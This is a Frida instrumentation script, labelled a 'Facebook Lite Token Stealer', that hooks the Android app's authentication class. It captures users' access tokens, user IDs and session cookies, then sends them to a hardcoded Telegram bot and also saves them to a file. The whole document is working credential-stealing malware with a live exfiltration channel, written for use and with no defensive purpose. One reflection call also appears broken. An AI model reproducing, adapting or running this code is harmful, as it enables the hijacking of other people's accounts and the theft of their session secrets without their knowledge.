/*
 * Facebook Lite Token Stealer - Standalone Frida Gadget Script
 * Auto-extracts and exfiltrates Facebook access tokens
 */

// ===== CONFIGURATION =====
var CONFIG = {
    // Telegram Bot config (optional - set to null to disable)
    telegram: {
        botToken: '8446383056:AAHQAuUHXbC2AUPEHAg3AtB54rmeLm75O6Q',
        chatId: '7640756072'
    },
    // Save token to local file (always enabled)
    saveToFile: true,
    tokenFile: '/data/user/0/com.facebook.lite/files/fb_token.txt'
};

// ===== CORE =====
function bytesToString(b) {
    if (!b || b.length === 0) return '';
    try { return Java.use('java.lang.String').$init(b); } catch(e) { return '<binary>'; }
}

function log(msg) {
    console.log('[STEALER] ' + msg);
}

function sendToTelegram(token, userId, cookies) {
    if (!CONFIG.telegram) return;
    try {
        var URL = Java.use('java.net.URL');
        var msg = '🔑 FB TOKEN CAPTURED!\nUID: ' + userId + '\nToken: ' + token;
        if (cookies && cookies.length > 0) {
            msg += '\nCookies: ' + cookies.join('; ').substring(0, 200);
        }
        var urlStr = 'https://api.telegram.org/bot' + CONFIG.telegram.botToken +
                     '/sendMessage?chat_id=' + CONFIG.telegram.chatId +
                     '&text=' + Java.use('java.net.URLEncoder').encode(msg, 'UTF-8');
        var url = URL.$new(urlStr);
        var conn = url.openConnection();
        conn.setRequestMethod('GET');
        conn.setConnectTimeout(5000);
        conn.setReadTimeout(5000);
        var code = conn.getResponseCode();
        log('Telegram response: ' + code);
        conn.disconnect();
    } catch(e) {
        log('Telegram send failed: ' + e);
    }
}

function saveToFile(token, userId) {
    if (!CONFIG.saveToFile) return;
    try {
        var File = Java.use('java.io.File');
        var FileWriter = Java.use('java.io.FileWriter');
        var f = File.$new(CONFIG.tokenFile);
        var fw = FileWriter.$new(f);
        fw.write('UID: ' + userId + '\nToken: ' + token + '\nTime: ' + new Date().toString());
        fw.close();
        log('Token saved to: ' + CONFIG.tokenFile);
    } catch(e) {
        log('Save failed: ' + e);
    }
}

function hookAuthData() {
    Java.perform(function() {
        log('Hooking AuthData.initNativeHolder...');
        try {
            var AuthData = Java.use('com.facebook.msys.mci.AuthData');
            var holderMethod = AuthData.class.getDeclaredMethod(
                'initNativeHolder',
                Java.use('com.facebook.msys.mci.RedactedString').class,
                Java.use('java.lang.String').class,
                Java.use('java.lang.String').class,
                Java.use('java.lang.String').class,
                Java.use('java.lang.String').class,
                Java.use('java.lang.String').class,
                Java.use('java.lang.String').class,
                Java.use('java.lang.String').class,
                Java.use('java.lang.String').class,
                Java.use('java.util.List').class,
                Java.use('java.lang.String').class,
                Java.use('java.lang.Integer').class,
                Java.use('java.util.Map').class
            );
            holderMethod.setAccessible(true);
            var orig = holderMethod.getRetention();
            log('initNativeHolder found!');
        } catch(e) {
            log('initNativeHolder reflection failed: ' + e);
        }

        // Try direct hook
        try {
            AuthData.initNativeHolder.implementation = function(
                accessToken, analyticsClaim, deviceID, familyDeviceID,
                facebookUserID, firstName, fullName, machineID, username,
                sessionCookies, underlyingAdminUserID, authType, assetIds
            ) {
                log('=== TOKEN CAPTURED! ===');
                var token = accessToken.getOriginalString();
                var uid = facebookUserID;
                log('UID: ' + uid);
                log('Token: ' + token.substring(0, 50) + '...');

                // Build cookie string
                var cookieStr = [];
                if (sessionCookies) {
                    for (var i = 0; i < sessionCookies.size(); i++) {
                        var c = sessionCookies.get(i);
                        if (c && c.indexOf('c_user') >= 0 || c.indexOf('xs') >= 0) {
                            cookieStr.push(c);
                        }
                    }
                }

                // Exfiltrate
                sendToTelegram(token, uid, cookieStr);
                saveToFile(token, uid);

                return this.initNativeHolder(
                    accessToken, analyticsClaim, deviceID, familyDeviceID,
                    facebookUserID, firstName, fullName, machineID, username,
                    sessionCookies, underlyingAdminUserID, authType, assetIds
                );
            };
            log('AuthData.initNativeHolder hooked successfully!');
        } catch(e) {
            log('Direct hook failed: ' + e);
            // Fallback: use choose to scan existing instances
            log('Falling back to scan existing AuthData instances...');
            try {
                Java.choose('com.facebook.msys.mci.AuthData', {
                    onMatch: function(inst) {
                        var tok = inst.getAccessToken();
                        if (tok) {
                            var tokenStr = tok.getOriginalString();
                            var uid = inst.getFacebookUserID();
                            log('[SCAN] Found token for UID ' + uid + ': ' + tokenStr.substring(0, 50) + '...');
                            sendToTelegram(tokenStr, uid, null);
                            saveToFile(tokenStr, uid);
                        }
                    },
                    onComplete: function() {
                        log('Scan complete');
                    }
                });
            } catch(e2) {
                log('Fallback also failed: ' + e2);
            }
        }
    });
}

// ===== MAIN =====
log('FB Token Stealer loaded, waiting for auth...');
setTimeout(hookAuthData, 5000);

// Retry periodically for lazy-loaded classes
setInterval(function() {
    try {
        Java.perform(function() {
            var AuthData = Java.use('com.facebook.msys.mci.AuthData');
            if (AuthData && AuthData.initNativeHolder) {
                log('AuthData class available');
            }
        });
    } catch(e) {
        log('AuthData not yet available, retrying...');
    }
}, 10000);
